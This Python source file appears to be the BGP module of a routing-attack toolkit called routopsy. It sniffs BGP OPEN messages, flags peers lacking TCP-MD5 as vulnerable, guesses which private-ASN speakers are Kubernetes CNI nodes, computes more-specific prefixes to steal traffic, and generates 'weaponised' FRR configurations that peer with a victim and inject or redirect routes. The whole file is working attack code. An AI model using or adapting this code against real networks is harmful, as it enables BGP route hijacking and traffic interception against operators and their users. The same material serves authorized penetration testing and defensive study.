from scapy.all import *
from scapy.contrib.bgp import BGPHeader, BGPOpen, BGPCapFourBytesASN

load_contrib('bgp')

from netaddr import IPAddress
from netaddr import IPNetwork
import ipaddress

import sys
sys.path.append("..")

from routopsy import protocol_parser
from routopsy.state import user_var
from routopsy import utility

from routopsy import docker_wrapper

# BGP speaks over TCP/179. AS_TRANS (23456) is used in the 2-byte my_as field
# when the real ASN is 4 bytes and carried in a capability instead.
AS_TRANS = 23456

# RFC 6996 private-use ASN ranges. Kubernetes CNI BGP implementations default
# into these: Calico's default is 64512, MetalLB/Cilium examples commonly use
# 64512/64513/65000..65535, and 4-byte private ASNs are also used at scale.
_PRIV_ASN_16 = (64512, 65534)
_PRIV_ASN_32 = (4200000000, 4294967294)
CALICO_DEFAULT_ASN = 64512


def is_private_asn(asn):
    """True if asn is in an RFC 6996 private-use range."""
    try:
        asn = int(asn)
    except (TypeError, ValueError):
        return False
    return (_PRIV_ASN_16[0] <= asn <= _PRIV_ASN_16[1] or
            _PRIV_ASN_32[0] <= asn <= _PRIV_ASN_32[1])


def is_host_route(target):
    """True if target is a single-host prefix (/32 IPv4, /128 IPv6)."""
    try:
        net = ipaddress.ip_network(target, strict=False)
    except (ValueError, TypeError):
        return False
    return net.prefixlen >= net.max_prefixlen


def compute_hijack_prefixes(target):
    """Prefix(es) to advertise to hijack traffic destined for `target`.

    Routers forward by longest-prefix match, so advertising a prefix that is
    *more specific* than the victim's route steals that traffic regardless of
    BGP attributes. For a block (e.g. a Kubernetes pod CIDR 10.244.0.0/16, or a
    MetalLB LoadBalancer pool 192.0.2.0/24) we return the two covering
    more-specifics one bit longer (/17, /25 ...), which always win.

    For a host route (a /32 LoadBalancer/service VIP) you cannot be more
    specific, so we return the equal prefix. Winning then depends on BGP
    best-path selection (shorter AS-path, higher LOCAL_PREF on iBGP, etc.)
    rather than longest-prefix match -- see is_host_route().
    """
    net = ipaddress.ip_network(target, strict=False)
    if net.prefixlen >= net.max_prefixlen:
        return [str(net)]
    return [str(s) for s in net.subnets(prefixlen_diff=1)]


def classify_bgp_speaker(asn):
    """Heuristic: does this BGP speaker look like a Kubernetes/CNI node?

    CNI BGP speakers (Calico, Cilium, MetalLB, kube-router) advertise pod and
    LoadBalancer/service prefixes from private-use ASNs. A private ASN on an
    unauthenticated session is a strong tell that the peer is a cluster node
    whose service routing can be hijacked. Returns (likely_cni, reason).
    """
    try:
        asn_i = int(asn)
    except (TypeError, ValueError):
        return False, ""
    if asn_i == CALICO_DEFAULT_ASN:
        return True, "AS {} is Calico's default ASN".format(CALICO_DEFAULT_ASN)
    if _PRIV_ASN_16[0] <= asn_i <= _PRIV_ASN_16[1]:
        return True, ("private 16-bit ASN (RFC 6996), common for CNI BGP "
                      "(Calico/MetalLB/Cilium)")
    if _PRIV_ASN_32[0] <= asn_i <= _PRIV_ASN_32[1]:
        return True, "private 32-bit ASN (RFC 6996), common for CNI BGP"
    return False, ""


def _extract_four_byte_asn(packet):
    """Return the 4-byte ASN from the OPEN's capabilities, if advertised."""
    try:
        for opt in packet[BGPOpen].opt_params:
            if opt.haslayer(BGPCapFourBytesASN):
                return opt[BGPCapFourBytesASN].asn
    except Exception:
        pass
    return None


def _has_tcp_md5(packet):
    """True if the TCP segment carries a TCP-MD5 signature option (kind 19)."""
    if not packet.haslayer(TCP):
        return False
    for opt in packet[TCP].options:
        # scapy names the MD5 signature option 'MD5'
        if opt[0] == 'MD5' or opt[0] == 19:
            return True
    return False


def detect_if_vulnerable(packet):
    # We fingerprint BGP speakers from their OPEN message. A session carried
    # without a TCP-MD5 signature (and without TCP-AO) is unauthenticated and
    # can be hijacked by a rogue speaker that the victim will peer with.
    if not packet.haslayer(BGPOpen):
        return False

    if _has_tcp_md5(packet):
        # Authenticated session - record it, but it is not trivially abusable.
        return False

    return True


def get_bgp_open_data(packet):
    open_msg = packet[BGPOpen]
    local_as = open_msg.my_as
    version = open_msg.version
    hold_time = open_msg.hold_time
    bgp_id = open_msg.bgp_id

    if local_as == AS_TRANS:
        four_byte = _extract_four_byte_asn(packet)
        if four_byte is not None:
            local_as = four_byte

    return local_as, bgp_id, hold_time, version


def get_packet_data(packet):
    sourceMac, sourceIP, destinationMac, destinationIP = protocol_parser.get_data_from_layer_two_and_three(packet)
    local_as, bgp_id, hold_time, version = get_bgp_open_data(packet)
    md5 = _has_tcp_md5(packet)

    return sourceMac, sourceIP, destinationMac, destinationIP, local_as, bgp_id, hold_time, version, md5


def build_configurations(packet):
    """Build the weaponised bgpd/staticd/pbrd configs.

    We stand up a BGP speaker that peers with the victim and injects/redirects
    routes. By default we use the victim's observed ASN as our own local ASN
    (the internal-BGP case: a compromised iBGP peer or route-reflector client),
    which is the most common unauthenticated-BGP scenario. For an eBGP target,
    pass --asn with the ASN the victim expects from this peer; our local ASN
    becomes that while the neighbour's remote-as stays the victim's observed ASN.
    """

    our_as = user_var.asn if user_var.asn else packet.local_as
    our_router_id = utility.get_ip_address_from_interface(user_var.interface)

    bgpd_config = '!\n'
    bgpd_config += 'router bgp {}\n'.format(our_as)
    bgpd_config += ' bgp router-id {}\n'.format(our_router_id)
    # Accept/advertise routes to eBGP peers without an explicit policy (FRR
    # requires a route-map on eBGP sessions by default since 7.x), and allow us
    # to advertise prefixes we do not actually have installed.
    bgpd_config += ' no bgp ebgp-requires-policy\n'
    bgpd_config += ' no bgp network import-check\n'
    bgpd_config += ' neighbor {} remote-as {}\n'.format(packet.source_ip, packet.local_as)
    bgpd_config += ' !\n'
    bgpd_config += ' address-family ipv4 unicast\n'
    # Advertise ourselves as the next hop for everything we originate. Without
    # this, locally-originated prefixes go out with next-hop 0.0.0.0 (especially
    # when peering over a dynamic-neighbour / listen-range session), which the
    # victim will not install, so the injected route never takes.
    bgpd_config += '  neighbor {} next-hop-self\n'.format(packet.source_ip)

    staticd_config = ''
    pbrd_config = ''

    if user_var.inject or user_var.redirect:

        count = 0

        bgpd_config += '  redistribute static\n'

        for ip in user_var.ipaddress:
            bgpd_config += '  network {}\n'.format(ip)

        for ip in user_var.redirectaddresses:
            bgpd_config += '  network {}\n'.format(ip)

        staticd_config += '!\n'
        pbrd_config += '!\n'
        pbrd_config += 'interface {}\n'.format(user_var.interface)
        pbrd_config += ' pbr-policy PBRMAP\n'

        for ip in user_var.ipaddress:
            staticd_config += 'ip route {} Null0\n'.format(ip)

            count += 1
            pbrd_config += '!\n'
            pbrd_config += 'pbr-map PBRMAP seq {}\n'.format(count)
            pbrd_config += ' match dst-ip {}\n'.format(ip)
            pbrd_config += ' set nexthop {}\n'.format(utility.get_default_gateway())

        for ip in user_var.redirectaddresses:
            staticd_config += 'ip route {} Null0\n'.format(ip)

            count += 1
            pbrd_config += '!\n'
            pbrd_config += 'pbr-map PBRMAP seq {}\n'.format(count)
            pbrd_config += ' match dst-ip {}\n'.format(ip)
            pbrd_config += ' set nexthop {}\n'.format(utility.get_default_gateway())

    bgpd_config += ' exit-address-family\n'
    bgpd_config += '!\n'
    staticd_config += '!\n'
    pbrd_config += '!\n'

    return bgpd_config, staticd_config, pbrd_config
